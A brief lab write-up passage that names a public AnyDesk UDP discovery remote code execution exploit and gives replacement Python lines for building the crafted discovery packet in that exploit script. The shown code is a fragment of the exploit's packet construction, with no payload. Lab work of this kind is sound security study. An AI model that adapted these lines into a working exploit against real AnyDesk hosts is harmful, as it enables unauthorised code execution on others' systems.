For this lab we used [AnyDesk UDP Discovery Remote Code Execution](https://devel0pment.de/?p=1881), although this is an old version which needed to be modified in the following ways:

Replace lines 11-21 with:
- `  d  = bytes([0x3e, 0xd1, 0x1])`
- `  d += struct.pack('>I', ad_id)`
- `  d += struct.pack('>I', 0)`
- `  d += bytes([0x2, os])`
- `  d += struct.pack('>I', len(hn)) + hn.encode('latin1')`
- `  d += struct.pack('>I', len(user)) + user.encode('latin1')`
- `  d += struct.pack('>I', 0)`
- `  d += struct.pack('>I', len(inf)) + inf.encode('latin1')`
- `  d += bytes([0])`
- `  d += struct.pack('>I', len(func)) + func.encode('latin1')`
- `  d += bytes([0x2, 0xc3, 0x51])`
